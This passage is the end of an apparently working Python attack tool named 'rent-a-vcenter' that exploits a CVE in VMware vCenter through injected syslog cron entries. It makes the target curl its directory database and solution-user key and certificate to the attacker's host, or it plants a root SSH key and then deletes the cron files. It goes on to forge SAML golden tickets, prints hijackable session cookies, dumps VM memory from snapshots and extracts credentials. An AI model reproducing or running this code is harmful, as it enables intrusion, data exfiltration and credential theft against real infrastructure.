        f"http://{lhost}:{port}/data.mdb ; "
        f"curl -sT /etc/vmware-vpx/ssl/vcsoluser.key "
        f"http://{lhost}:{port}/vcsoluser.key ; "
        f"curl -sT /etc/vmware-vpx/ssl/vcsoluser.crt "
        f"http://{lhost}:{port}/vcsoluser.crt\n"
    )
    _cve59310_send_syslog(target, tag, cron_body)
    print(f"[+] CVE-2026-59310 syslog packet sent — target will push files to {lhost}:{port}")


def _cve59310_wait_for_files(receiver, timeout=300):
    """Wait for the target to push data.mdb to our receiver."""
    print("[*] Listening for uploads (cron fires within ~60s)...")
    deadline = time.time() + timeout
    while time.time() < deadline:
        if 'data.mdb' in receiver.received:
            time.sleep(5)
            return True
        time.sleep(2)
    return 'data.mdb' in receiver.received


# ── SSH mode (--ssh): SSH key injection with self-destruct timer ──────────────

def _cve59310_exploit_ssh(target, ssh_key, tag):
    """Deploy SSH key on the target via cron.

    The cron entry:
      1. Adds the SSH public key to /root/.ssh/authorized_keys
      2. Self-deletes BOTH cron files (cron entry + syslog log) immediately
      3. Resets rsyslog
      4. Starts a background self-destruct timer that removes the SSH key
         after 10 minutes (safety net if the tool's cleanup fails)
    """
    pubkey = Path(str(ssh_key) + ".pub").read_text().strip()
    pubkey_b64 = pubkey.split()[1]
    cron_body = (
        f"* * * * * root "
        f"mkdir -p /root/.ssh ; "
        f"grep -qF '{pubkey_b64}' /root/.ssh/authorized_keys 2>/dev/null || "
        f"echo '{pubkey}' >> /root/.ssh/authorized_keys ; "
        f"kill -HUP $(pgrep rsyslog) 2>/dev/null ; "
        f"rm -f /etc/cron.d/{tag}-syslog.log ; "
        f"rmdir /etc/cron.d/{tag} 2>/dev/null ; "
        f"(sleep 600 ; "
        f"grep -vF '{pubkey_b64}' /root/.ssh/authorized_keys > /tmp/.rav_ak 2>/dev/null ; "
        f"mv -f /tmp/.rav_ak /root/.ssh/authorized_keys 2>/dev/null ; "
        f"[ -s /root/.ssh/authorized_keys ] || rm -f /root/.ssh/authorized_keys ; "
        f"rm -f /tmp/.rav_ak) &\n"
    )
    _cve59310_send_syslog(target, tag, cron_body)
    print("[+] CVE-2026-59310 syslog packet sent (SSH mode)")


def _cve59310_wait_ssh(target, ssh_key, timeout=90):
    """Wait for SSH root access. Returns True on success, False on timeout."""
    print("[*] Waiting for SSH (cron fires within ~60s)...")
    deadline = time.time() + timeout
    while time.time() < deadline:
        r = subprocess.run(
            ["ssh", "-i", str(ssh_key), "-o", "StrictHostKeyChecking=no",
             "-o", "ConnectTimeout=3", "-o", "BatchMode=yes",
             f"root@{target}", "echo ok"],
            capture_output=True, stdin=subprocess.DEVNULL
        )
        if r.returncode == 0:
            print("[+] Root SSH established")
            return True
        time.sleep(5)
    return False


def _cve59310_pull_mdb(target, ssh_key, dest):
    """Pull data.mdb via SCP. Returns True on success."""
    r = subprocess.run([
        "scp", "-i", str(ssh_key), "-o", "StrictHostKeyChecking=no",
        f"root@{target}:/storage/db/vmware-vmdir/data.mdb", str(dest)
    ], capture_output=True, stdin=subprocess.DEVNULL)
    if r.returncode != 0:
        print(f"[-] SCP failed: {r.stderr.decode().strip()}")
        return False
    print(f"[+] data.mdb pulled ({dest.stat().st_size >> 20} MB)")
    return True


def _cve59310_pull_sol_creds(target, ssh_key, work_dir):
    key_dest = work_dir / 'vcsoluser.key'
    cert_dest = work_dir / 'vcsoluser.crt'
    for src, dst in [
        ('/etc/vmware-vpx/ssl/vcsoluser.key', key_dest),
        ('/etc/vmware-vpx/ssl/vcsoluser.crt', cert_dest),
    ]:
        r = subprocess.run([
            "scp", "-i", str(ssh_key), "-o", "StrictHostKeyChecking=no",
            f"root@{target}:{src}", str(dst)
        ], capture_output=True, stdin=subprocess.DEVNULL)
        if r.returncode != 0:
            print("[!] Could not pull solution user creds — VIM session may be unavailable")
            return None, None
    print("[+] Solution user creds pulled")
    return key_dest.read_text(), cert_dest.read_text()


def _cve59310_cleanup_ssh(target, ssh_key):
    """Remove SSH key and kill the self-destruct timer. Cron is already self-deleted."""
    print("[*] Cleaning up SSH key from target...")
    pubkey_b64 = Path(str(ssh_key) + ".pub").read_text().strip().split()[1]
    base = ["ssh", "-i", str(ssh_key), "-o", "StrictHostKeyChecking=no",
            "-o", "ConnectTimeout=5", "-o", "BatchMode=yes", f"root@{target}"]
    r = subprocess.run(base + [
        f"pkill -f 'sleep 600' 2>/dev/null ; "
        f"grep -vF '{pubkey_b64}' /root/.ssh/authorized_keys > /tmp/.rav_ak 2>/dev/null ; "
        f"mv -f /tmp/.rav_ak /root/.ssh/authorized_keys 2>/dev/null ; "
        f"[ -s /root/.ssh/authorized_keys ] || rm -f /root/.ssh/authorized_keys ; true"
    ], capture_output=True, stdin=subprocess.DEVNULL, timeout=15)
    if r.returncode == 0:
        print("[+] SSH key removed — vCenter restored")
    else:
        print("[!] SSH cleanup may have failed — key auto-removes in ~10 minutes")


# ─── argument parser ────────────────────────────────────────────────────────────

def parse_args():
    ap = argparse.ArgumentParser(
        prog='rent-a-vcenter',
        description='vCenter SAML golden ticket — session, VM memory dump, credential extraction',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''\
examples:
  rent-a-vcenter -t 192.168.1.10                              # SMB, anonymous
  rent-a-vcenter -t 192.168.1.10 -u admin -p 'P@ss' -d CORP  # SMB, authenticated
  rent-a-vcenter -t 192.168.1.10 --cve                        # CVE via HTTP (default)
  rent-a-vcenter -t 192.168.1.10 --cve --http-port 8443       # CVE, specific receiver port
  rent-a-vcenter -t 192.168.1.10 --cve --lhost 10.0.0.5       # CVE, explicit attacker IP
  rent-a-vcenter -t 192.168.1.10 --cve --ssh                  # CVE via SSH/SCP (fallback)
  rent-a-vcenter --local-path /path/to/data.mdb               # local file
''',
    )
    src = ap.add_mutually_exclusive_group()
    src.add_argument('-t', metavar='HOST',
                    help='target host for SMB or --cve')
    src.add_argument('--local-path', metavar='PATH', dest='local_path',
                    help='data.mdb file or archive')
    ap.add_argument('--cve', action='store_true',
                    help='exploit CVE-2026-59310 on -t target; default: target curls files '
                         'to us (no SSH), use --ssh for SSH/SCP fallback')
    ap.add_argument('--ssh', action='store_true',
                    help='use SSH/SCP for --cve file transfer (default: HTTP receiver on our box)')
    ap.add_argument('--ssh-key', metavar='PATH', default=None,
                    help='SSH key for --cve --ssh (auto-detected from ~/.ssh if omitted)')
    ap.add_argument('--lhost', metavar='IP', default=None,
                    help='our IP for --cve HTTP receiver (auto-detected if omitted)')
    ap.add_argument('--http-port', metavar='PORT', type=int, default=None,
                    help='port for --cve HTTP receiver (random 10000-60000 if omitted)')
    ap.add_argument('-u', metavar='USER', default='')
    ap.add_argument('-p', metavar='PASS', default=None)
    ap.add_argument('-d', metavar='DOMAIN', default=None)
    ap.add_argument('--out', metavar='DIR', default='./loot')
    ap.add_argument('--timeout', metavar='SECONDS', type=int, default=600)
    ap.add_argument('-v', '--verbose', action='store_true')

    if len(sys.argv) == 1:
        ap.print_help()
        sys.exit(0)

    args = ap.parse_args()

    if not args.t and not args.local_path:
        ap.print_help()
        sys.exit(1)
    if args.cve and not args.t:
        ap.error('--cve requires -t TARGET')

    if args.ssh and not args.cve:
        ap.error('--ssh requires --cve')
    if args.cve and args.ssh and not args.ssh_key:
        ssh_dir = Path.home() / '.ssh'
        for candidate in sorted(ssh_dir.glob('*')):
            if candidate.suffix == '.pub' or not candidate.is_file():
                continue
            if (ssh_dir / (candidate.name + '.pub')).exists():
                args.ssh_key = str(candidate)
                break
        if not args.ssh_key:
            ap.error(
                'no SSH key found in ~/.ssh — generate one with:\n'
                '  ssh-keygen -f ~/.ssh/id_rsa -N ""\n'
                'or specify one with --ssh-key PATH'
            )

    return args


# ─── main ───────────────────────────────────────────────────────────────────────

def main():
    args = parse_args()
    _check_dependencies(args)

    work_dir   = Path(tempfile.mkdtemp(prefix='rav_'))
    output_dir = Path(args.out)
    cve_tag             = None
    cve_mode            = None
    cve_ssh_established = False
    cve_receiver        = None

    def _on_interrupt(sig, frame):
        signal.signal(signal.SIGINT, signal.SIG_DFL)
        signal.signal(signal.SIGTERM, signal.SIG_DFL)
        print('\n[!] Interrupted — cleaning up...')
        try:
            if cve_receiver:
                cve_receiver.shutdown()
            if cve_mode == 'ssh' and cve_ssh_established:
                _cve59310_cleanup_ssh(args.t, Path(args.ssh_key))
            elif cve_mode == 'ssh' and cve_tag:
                print('[!] Cron already self-deleted; SSH key auto-removes in ~10 minutes')
        except Exception:
            pass
        shutil.rmtree(work_dir, ignore_errors=True)
        sys.exit(1)

    signal.signal(signal.SIGINT, _on_interrupt)
    signal.signal(signal.SIGTERM, _on_interrupt)

    try:
        cve_sol_key = cve_sol_cert = None
        if args.local_path:
            paths = discover_local(args.local_path)
        elif args.cve:
            cve_tag = f"rce{int(time.time()) & 0xffff:04x}"

            if args.ssh:
                # SSH mode
                cve_mode = 'ssh'
                ssh_key = Path(args.ssh_key)
                mdb_tmp = work_dir / 'data.mdb'
                _cve59310_exploit_ssh(args.t, ssh_key, cve_tag)
                if not _cve59310_wait_ssh(args.t, ssh_key):
                    print('[-] SSH timed out')
                    print('[!] Cron already self-deleted; SSH key auto-removes in ~10 minutes')
                    sys.exit(1)
                cve_ssh_established = True
                if not _cve59310_pull_mdb(args.t, ssh_key, mdb_tmp):
                    sys.exit('[-] SCP failed')
                cve_sol_key, cve_sol_cert = _cve59310_pull_sol_creds(
                    args.t, ssh_key, work_dir)
                paths = [mdb_tmp]
            else:
                # HTTP mode (default) — target pushes files to our receiver
                cve_mode = 'http'
                port = args.http_port or random.randint(10000, 60000)
                lhost = args.lhost or _get_local_ip(args.t)
                cve_receiver = _cve59310_start_receiver(port, work_dir)
                _cve59310_exploit_http(args.t, cve_tag, lhost, port)
                if not _cve59310_wait_for_files(cve_receiver):
                    cve_receiver.shutdown()
                    print('[-] Target did not push files — check network/firewall')
                    print(f'[*] Ensure {lhost}:{port} is reachable from target')
                    print('[*] Retry with --lhost IP, or --cve --ssh for SSH/SCP')
                    sys.exit(1)
                cve_receiver.shutdown()
                mdb_tmp = work_dir / 'data.mdb'
                if not mdb_tmp.exists():
                    sys.exit('[-] data.mdb not received from target')
                sol_key_path = work_dir / 'vcsoluser.key'
                sol_cert_path = work_dir / 'vcsoluser.crt'
                if sol_key_path.exists() and sol_cert_path.exists():
                    cve_sol_key = sol_key_path.read_text()
                    cve_sol_cert = sol_cert_path.read_text()
                paths = [mdb_tmp]
        else:
            try:
                paths = discover_smb(args.t, args.u or '', args.p or '', args.d or '')
            except Exception as e:
                sys.exit(f'[-] SMB discovery failed on {args.t}: {e}')

        mdb_path = resolve_mdb(paths, work_dir)
        output_dir.mkdir(parents=True, exist_ok=True)
        _mdb_dest = output_dir / 'data.mdb'
        if mdb_path.resolve() != _mdb_dest.resolve():
            shutil.copy2(mdb_path, _mdb_dest)
        sol_key, sol_cert = resolve_solution_creds(paths, verbose=args.verbose)
        if args.cve and cve_sol_key:
            sol_key, sol_cert = cve_sol_key, cve_sol_cert
            (output_dir / 'vcsoluser.key').write_text(cve_sol_key)
            (output_dir / 'vcsoluser.crt').write_text(cve_sol_cert)
        try:
            key_pem, cert1_pem, cert2_pem, mdb_domain = certs_from_mdb(mdb_path, args.verbose)
        except SystemExit:
            print('[!] Built-in MDB parser failed — trying brute-force cert scan...')
            key_pem, cert1_pem, cert2_pem, mdb_domain = _bruteforce_certs_from_mdb(mdb_path, args.verbose)
        domain = args.d or mdb_domain

        target = extract_vcenter_fqdn_from_mdb(mdb_path) or (args.t if args.cve else None)
        if not target:
            sys.exit('[-] Could not extract vCenter address from data.mdb')

        print(f'\n[+] vCenter: {target}')
        print('[1] Obtain admin session token')
        print('[2] Enumerate VMs and dump credentials')
        choice = input('[?] Select action (1/2): ').strip()
        if choice not in ('1', '2'):
            return

        hostname              = get_vcenter_hostname(target)
        authn_id, relay_state = get_saml_authn_request(target, verbose=args.verbose)
        signed                = build_and_sign_saml(target, hostname, domain,
                                                     key_pem, cert1_pem, cert2_pem, authn_id)

        if choice == '1':
            # Authenticate — layered, each path verified independently:
            #   1. golden ticket via the same SP-initiated flow as option 2
            #      (RelayState optional: some deployments redirect without one),
            #   2. golden ticket IdP-initiated on a primed session (needs RelayState),
            #   3. solution-user STS token.
            # Success is judged by _verify_ui_session(): h5-config when it answers,
            # otherwise the VSPHERE-USERNAME cookie.  A 404/HTML h5-config is never fatal.
            ui_session   = None
            session_user = None
            verdict      = 'unknown'

            print('[*] Trying golden ticket (SP-initiated, same flow as option 2)...')
            try:
                cname, cval, ui_session = saml_login(target, signed, relay_state)
                session_user, verdict = _verify_ui_session(target, ui_session,
                                                           verbose=args.verbose)
                if not _report_session('Golden ticket', session_user, verdict, ui_session):
                    ui_session = None
            except Exception as _e:
                print(f'[-] Golden ticket failed: {_e}')
                ui_session = None

            if not ui_session:
                print('[*] Trying golden ticket (IdP-initiated, primed relay state)...')
                try:
                    _signed_idp = build_and_sign_saml_idp_initiated(
                        target, hostname, domain, key_pem, cert1_pem, cert2_pem)
                    cname, cval, ui_session = saml_login_sp_initiated(
                        target, _signed_idp, verbose=args.verbose)
                    session_user, verdict = _verify_ui_session(target, ui_session,
                                                               verbose=args.verbose)
                    if not _report_session('Golden ticket (IdP-initiated)', session_user,
                                           verdict, ui_session):
                        ui_session = None
                except Exception as _e:
                    print(f'[-] Golden ticket (IdP-initiated) failed: {_e}')
                    ui_session = None

            if not ui_session and sol_key and sol_cert:
                print('[*] Falling back to solution-user STS token...')
                try:
                    cname, cval, ui_session = saml_login_sol_user(
                        target, sol_key, sol_cert, domain, verbose=args.verbose)
                    session_user, verdict = _verify_ui_session(target, ui_session,
                                                               verbose=args.verbose)
                    if not _report_session('Solution-user', session_user, verdict, ui_session):
                        ui_session = None
                except Exception as _e:
                    print(f'[-] Solution-user STS failed: {_e}')
                    ui_session = None

            if not ui_session:
                print('[-] All authentication paths failed')
                return


            print(f'\n{"="*60}')
            print(f'[+] {"Verified" if verdict == "h5" else "Session (unverified)"}: {session_user}')
            print(f'\n[!] First: open DevTools on https://{target}, go to')
            print(f'    Application > Cookies > https://{target} and delete ALL')
            print(f'    existing cookies for that host.')
            print(f'\n[*] Then paste these into the browser Console:\n')
            for c in ui_session.cookies:
                print(f"    document.cookie='{c.name}={c.value}; path=/ui'")
            print(f'\n[*] Then navigate to: https://{target}/ui/')
            print(f'{"="*60}\n')
            return


        try:
            cname, cval, ui_session = saml_login(target, signed, relay_state)
        except RuntimeError as _e:
            print(f'[-] {_e}')
            return
        print(f'\n[+] https://{target}/ui/')
        print(f'    {cname}={cval}')
        for extra in ('VSPHERE-CLIENT-SESSION-INDEX', 'VSPHERE-USERNAME'):
            v = ui_session.cookies.get(extra)
            if v:
                print(f'    {extra}={v}')

        # choice 2 — get VIM SOAP session and enumerate VMs
        vc = VCenterSession(target, cname, cval,
                            vcenter_pass=args.p,
                            domain=domain,
                            sol_key_pem=sol_key,
                            sol_cert_pem=sol_cert,
                            idp_cert_pem=cert1_pem,
                            ui_session=ui_session,
                            verbose=args.verbose)

        if vc._vim_cookie:
            print(f'    vmware_soap_session={vc._vim_cookie}')
        elif vc._cert_stale:
            print('[!] Backup cert is stale — VIM session unavailable')
            return

        if not vc._vim_cookie:
            print('[!] VIM session unavailable — cannot enumerate VMs')
            return

        vms = soap_list_vms(target, vc._vim_cookie, verbose=args.verbose)
        if not vms:
            print('[-] No VMs found')
            return

        running = [v for v in vms if v.get('power_state') in ('poweredOn', 'POWERED_ON')]
        n_off = len(vms) - len(running)
        print(f'\n[*] VMs ({len(running)} running, {n_off} powered-off):')
        selected = _select_vms(vms)

        if not selected:
            return

        output_dir.mkdir(parents=True, exist_ok=True)

        for vm in selected:
            vm_id   = vm.get('vm', '')
            vm_name = vm.get('name', vm_id)

            # Resolve ESXi host for direct download
            _esxi_host = None
            _host_moref = vm.get('hostMoRef', '')
            if _host_moref and vc._vim_cookie:
                _esxi_host = soap_get_host_name(
                    target, vc._vim_cookie, _host_moref, args.verbose)
                if _esxi_host:
                    print(f'[*] VM runs on ESXi: {_esxi_host}')

            _is_on = vm.get('power_state') in ('poweredOn', 'POWERED_ON')
            vmsd_snaps = _discover_existing_snapshots(vc, vm_name,
                                                       snap_info=vm.get('snapshots', {}),
                                                       verbose=args.verbose,
                                                       vm_path=vm.get('vmPath', ''))

            target_files = None
            if not _is_on:
                if vmsd_snaps:
                    snap_choice, snap_entry = _select_snapshot_menu(vmsd_snaps, vm_name)
                    if snap_choice == 'existing':
                        stem = snap_entry['stem']
                        target_files = [f'{stem}.vmem', f'{stem}.vmsn']
                    else:
                        print(f'[!] {vm_name} is powered off — cannot create new snapshot')
                        continue
                else:
                    print(f'[-] {vm_name} is powered off with no existing snapshots — skipping')
                    continue
            else:
                snap_choice, snap_entry = _select_snapshot_menu(vmsd_snaps, vm_name)
                if snap_choice == 'existing':
                    stem = snap_entry['stem']
                    target_files = [f'{stem}.vmem', f'{stem}.vmsn']

            if _is_on and snap_choice != 'existing':
                snap_task = soap_create_snapshot(target, vc._vim_cookie, vm_id,
                                                 verbose=args.verbose)
                if snap_task:
                    ok = soap_wait_for_task(target, vc._vim_cookie, snap_task,
                                            timeout=args.timeout, verbose=args.verbose)
                    if not ok:
                        # If the host is disconnected, try to reconnect it and retry once
                        disconnected = soap_get_disconnected_hosts(target, vc._vim_cookie)
                        if disconnected:
                            for h_moref, h_name in disconnected:
                                print(f'[*] Reconnecting disconnected host: {h_name or h_moref}')
                                if soap_reconnect_host(target, vc._vim_cookie, h_moref):
                                    print(f'[+] Host reconnected — retrying snapshot')
                                    snap_task2 = soap_create_snapshot(target, vc._vim_cookie,
                                                                       vm_id, verbose=args.verbose)
                                    if snap_task2 and soap_wait_for_task(
                                            target, vc._vim_cookie, snap_task2,
                                            timeout=args.timeout, verbose=args.verbose):
                                        break
                                else:
                                    print(f'[-] Host reconnect failed — trying existing memory files')
                        else:
                            print('    [!] Snapshot did not complete — trying existing memory files')
                else:
                    print('    [!] Snapshot creation failed — trying existing memory files')

            if not (shutil.which('vmkatz') or shutil.which('vol')
                    or shutil.which('vol3') or shutil.which('volatility3')):
                print('[!] vmkatz not found — run install.sh to build it')
                print('[!] Skipping download (no credential extractor available)')
                continue

            files = _download_memory_files(vc, vm_name, vm.get('vmPath', ''),
                                           output_dir, args.verbose,
                                           target_names=target_files,
                                           esxi_host=_esxi_host)

            if not files:
                print(f'[-] No memory files found for {vm_name}')
                continue

            vmem = [f for f in files if f.suffix == '.vmem']
            if not vmem:
                print(f'[-] vmem not found for {vm_name} — snapshot may not include memory')
                continue

            # Only remove the snapshot we created — never touch pre-existing ones
            if snap_choice == 'new' and vc._vim_cookie:
                soap_remove_all_snapshots(target, vc._vim_cookie, vm_id,
                                          verbose=args.verbose)

            _extract_creds(vmem[0], output_dir)

        print(f'\n[+] Done — output in {output_dir.resolve()}')

    finally:
        if cve_receiver:
            try:
                cve_receiver.shutdown()
            except Exception:
                pass
        shutil.rmtree(work_dir, ignore_errors=True)
        if cve_mode == 'ssh' and cve_ssh_established:
            _cve59310_cleanup_ssh(args.t, Path(args.ssh_key))
        elif cve_mode == 'ssh' and cve_tag and not cve_ssh_established:
            print('[!] Cron already self-deleted; SSH key auto-removes in ~10 minutes')


if __name__ == '__main__':
    main()
